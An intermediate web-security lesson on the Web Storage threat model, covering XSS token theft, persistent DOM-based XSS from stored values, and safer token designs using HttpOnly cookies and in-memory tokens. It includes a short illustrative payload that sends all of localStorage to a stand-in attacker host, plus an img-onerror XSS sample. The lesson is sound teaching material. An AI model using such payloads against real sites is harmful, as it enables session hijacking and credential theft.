---
summary: Web Storage has no access control inside an origin, no encryption and no expiry, so what you put there is only as safe as every script that runs on your page. You will learn the real threats, why tokens in localStorage are risky, how stored data can itself become an attack vector, and what safer designs look like.
difficulty: intermediate
minutes: 35
objectives:
  - Explain the Web Storage security model and what the same-origin boundary does and does not protect
  - Describe how cross-site scripting turns readable storage into stolen credentials
  - Compare token storage in localStorage, HttpOnly cookies and memory, and choose a design
  - Treat values read from storage as untrusted input and avoid storage-based DOM XSS
  - Apply practical hygiene: what never to store, clearing on logout, shared-origin risks
---

## Introduction

`localStorage` is so convenient that it tends to become a dumping ground: user profiles, feature flags, API responses, and, very often, authentication tokens. The security question is not "is `localStorage` secure?" but "**who can read and write it, and what happens if the wrong code does?**" The answer is: every script that runs on your origin can read and write all of it, with no exceptions. That makes the security of your stored data equal to the security of every line of JavaScript your page executes, including third-party analytics, chat widgets, A/B testing tools and every npm dependency in your bundle.

This lesson explains the model, the threats that follow from it, and the designs teams use instead of putting secrets in storage.

## Before you start

- [[b3-web-storage]] — scope and API of `localStorage` and `sessionStorage`.
- [[b3-same-origin]] — the same-origin policy, the boundary Web Storage relies on.
- [[b3-xss]] — cross-site scripting, the main threat to client-side storage.
- [[b3-cookie-security-model]] — `HttpOnly`, `Secure` and `SameSite`, for the comparison.

## The security model

The only boundary Web Storage enforces is the **origin**. Script from `https://evil.example` cannot read `https://bank.example`'s storage, because the same-origin policy keeps their storage areas apart. Inside one origin there is **no further access control**:

- Any script executing in a document of that origin, whatever URL it was loaded from, can read every key. A `<script src="https://cdn.analytics.com/a.js">` tag runs with your page's origin, so it has full access.
- There is no equivalent of `HttpOnly`: you cannot store a value that only the browser or server can see.
- There is no path scoping: an app at `/admin` and a user-generated page at `/u/alice` on the same origin share one storage area.
- Data is **stored unencrypted** on disk in the browser profile, readable by malware or anyone with access to the user's account on that machine. Browser disk encryption is not something the web platform promises.
- There is no expiry. A token written today is still there months later unless you delete it.

The origin boundary is also worth checking in the other direction: `http://` and `https://` versions of a site are different origins, so a site that ever served pages over plain HTTP had storage that a network attacker could read and modify by injecting script into those pages.

## Threat 1: cross-site scripting reads everything

**Cross-site scripting (XSS)** is any bug that lets an attacker's JavaScript run in your page: an unescaped comment rendered with `innerHTML`, a vulnerable dependency, a compromised CDN. Once it runs, stealing storage takes one line:

```js title="attacker-payload.js"
// What injected script does with storage (illustrative; do not run against real sites)
fetch('https://attacker.example/collect', {
  method: 'POST',
  body: JSON.stringify({ ...localStorage }), // every key and value on the origin
  mode: 'no-cors',
});
```

If an access or refresh token is among those values, the attacker can now use it from their own machine, for as long as it is valid, without the user's browser being involved at all. That is the critical difference from a token in an `HttpOnly` cookie: injected script cannot read that cookie, so it cannot exfiltrate it. The attacker can still make requests *from the victim's browser* while the page is open (the cookie is attached automatically), so XSS remains serious either way, but the damage is confined to that session window rather than handing over a reusable credential.

Supply-chain attacks make this realistic rather than theoretical: the more third-party JavaScript a page loads, the more parties can read its storage.

## Threat 2: stored data as an attack vector

The reverse direction is subtler. Values in storage are **untrusted input**: the user can edit them in DevTools, a browser extension can write them, an earlier XSS can plant a payload that survives after the bug is fixed, and another app on the same origin can write the same key. Code that renders stored values as HTML turns them into script:

```js title="unsafe-render.js"
// Vulnerable: a stored "display name" is treated as HTML
const name = localStorage.getItem('app:displayName') ?? '';
document.querySelector('#greeting').innerHTML = `Hello, ${name}`;

// If storage holds  <img src=x onerror="alert(document.domain)">  the handler runs.

// Safe: treat it as text
document.querySelector('#greeting').textContent = `Hello, ${name}`;
```

This is a form of **DOM-based XSS** ([[b3-xss-dom-based]]), and because the payload lives in persistent storage it reruns on every page load: a *persistent* client-side XSS. The rules are the same as for any input: render with `textContent` or a framework's escaping (React escapes text by default), never pass stored strings to `innerHTML`, `eval`, `new Function`, `setTimeout(string)` or `dangerouslySetInnerHTML`, and validate the shape of parsed JSON before using it.

Never make **authorisation decisions** from storage either. A `localStorage` flag `isAdmin: true` can be set by anyone with DevTools; the server must enforce every permission. Client-side flags may only control what the UI *shows*.

## Where should tokens live?

This is the classic interview and design question. The honest answer compares the threats:

| Storage | Readable by injected script | Sent automatically | Survives reload | Main risk |
|---|---|---|---|---|
| `localStorage` | yes | no | yes | XSS steals a reusable token |
| `sessionStorage` | yes | no | yes, per tab | same, slightly shorter lifetime |
| `HttpOnly; Secure; SameSite` cookie | no | yes | yes | CSRF, mitigated by `SameSite` and CSRF tokens |
| JavaScript memory (a variable) | yes, while running | no | no | XSS can use it during the session; lost on reload |

The design most security guidance (including the OWASP cheat sheets) points to:

1. Keep the long-lived credential (session id or **refresh token**) in an **`HttpOnly`, `Secure`, `SameSite=Lax` or `Strict` cookie**, scoped narrowly (for example `Path=/auth/refresh`).
2. If an API needs a bearer **access token**, keep it **only in memory**, short-lived (minutes), and obtain a fresh one from the refresh endpoint after a reload.
3. Defend against CSRF for cookie-authenticated endpoints with `SameSite` plus a CSRF token or `Origin` checks.
4. Treat XSS prevention as the real defence: a strict **Content Security Policy** ([[b3-csp]]), output escaping, and auditing third-party scripts ([[b3-xss-prevention]]).

`localStorage` tokens are not automatically a vulnerability: many single-page apps use them, and some architectures (third-party APIs on another domain, no backend you control) make cookies awkward. But choosing them means accepting that any XSS becomes credential theft, so it should be a deliberate decision with short token lifetimes, not a default.

## What else not to store

Personal data (addresses, health information, full names with identifiers), payment details, API keys or secrets of any kind (any key shipped to the browser is public anyway), and anything a shared-computer user should not see after the previous user left. Because data has no expiry and is unencrypted on disk, a library computer or a shared family laptop keeps it indefinitely.

Safe candidates are values whose disclosure or tampering does no harm: theme, layout, dismissed banners, non-sensitive cached data that the server re-validates.

## Hygiene

- **Namespace keys** (`app:...`) and clear your own keys on logout. Logout should also clear in-memory state and, for other tabs, broadcast the change ([[b3-storage-events]]).
- **Do not share an origin** between trusted apps and user-controlled content. User pages belong on a separate domain (GitHub uses `github.io` for Pages for exactly this kind of reason) so their scripts cannot read your storage.
- **Validate** everything you parse: check types and ranges, and discard on mismatch ([[b3-storage-serialization]]).
- **Version and expire** cached data by storing a timestamp and ignoring stale entries, since storage itself never expires anything.
- **Encrypting** values with the Web Crypto API only helps against attackers who can read the disk but not run script; injected script can call the same decrypt function. It is rarely worth the complexity.
- **Clear-Site-Data**: a server can send the `Clear-Site-Data: "storage"` response header (for example on logout) to tell the browser to wipe the origin's storage. Browser support for each directive varies; check before relying on it.

## Common mistakes

> [!MISTAKE] "It's same-origin, so it's safe"
> The same-origin policy keeps *other sites* out. It does nothing about third-party scripts you load or XSS in your own pages, which run *as* your origin.

- **Rendering stored values with `innerHTML`.** Use `textContent` or framework escaping.
- **Trusting client flags for permissions.** The server must enforce authorisation.
- **Assuming `sessionStorage` is safer for tokens.** It is equally readable by script; it only lives shorter.
- **Forgetting logout cleanup.** Data persists for the next person on the machine.

> [!INTERVIEW] What interviewers listen for
> Naming XSS as the threat, explaining why `HttpOnly` matters, acknowledging the CSRF trade-off of cookies, and mentioning CSP and short-lived tokens as defence in depth.

## Interview perspective

**"Is it safe to store a JWT in localStorage?"** Explain that any XSS can read and exfiltrate it, producing a reusable credential; contrast with an `HttpOnly` cookie that script cannot read but which needs CSRF protection; recommend refresh token in an `HttpOnly` cookie and short-lived access token in memory; note that XSS prevention is still the real fix.

**"Can a user tamper with localStorage? So what?"** Yes, freely. So never base authorisation on it and treat every read as untrusted input.

## Practice

1. Audit a page you have built: list every key in `localStorage` and `sessionStorage` and classify each as safe, sensitive or secret.
2. Rewrite a login flow that stores an access token in `localStorage` to use an `HttpOnly` refresh cookie and an in-memory access token. Describe what happens on reload.
3. Find every place your code reads storage and check whether any value reaches HTML, a URL or `eval`.

```quiz
Q: An attacker finds an XSS bug on a site that keeps its refresh token in `localStorage`. What is the main additional damage compared with keeping it in an `HttpOnly` cookie?
- [ ] None; XSS can read HttpOnly cookies too
- [x] The attacker can copy the token and use it from their own machine after the victim closes the page
- [ ] The attacker can read other sites' localStorage as well
- [ ] The token is sent to the attacker automatically on every request
> Script cannot read an `HttpOnly` cookie, so XSS is limited to making requests from the victim's open page. A token in `localStorage` can be exfiltrated and replayed elsewhere for its whole lifetime. The same-origin policy still stops access to other sites' storage.
```

```quiz
Q: Which statement about a value read with `localStorage.getItem` is correct?
- [ ] It is safe to insert into `innerHTML` because only your own code can write storage
- [ ] It is encrypted at rest by the browser
- [x] It must be treated as untrusted input, because users, extensions and earlier XSS can change it
- [ ] It expires automatically when the user logs out
> Storage has no integrity protection. Anything that runs on the origin, or a user with DevTools, can write it, so rendering it as HTML can create persistent DOM-based XSS.
```

## Quick revision {#quick-revision}

- Only boundary: origin. Inside it, every script (including third-party) reads and writes everything. No `HttpOnly`, no path scoping, no expiry, unencrypted on disk.
- XSS + token in storage = stolen, replayable credential. `HttpOnly` cookie limits XSS to in-session abuse.
- Stored values are untrusted: render with `textContent`, never `innerHTML`/`eval`; validate parsed JSON; never authorise from storage.
- Token design: refresh/session in `HttpOnly; Secure; SameSite` cookie; access token in memory, short-lived; CSRF defences for cookies; CSP and escaping against XSS.
- Do not store PII, payment data, secrets. Namespace keys, clear on logout, separate origins for user content, consider `Clear-Site-Data`.

## Key takeaways {#key-takeaways}

- Web Storage is as secure as the least trustworthy script on your origin.
- The main threat is XSS: it turns anything in storage, especially tokens, into attacker data.
- Data flows both ways: storage contents are untrusted input and can carry persistent XSS.
- Prefer `HttpOnly` cookies for credentials and memory for short-lived tokens, and invest in preventing XSS.
- Keep storage for harmless, recoverable data, and clean it up on logout.
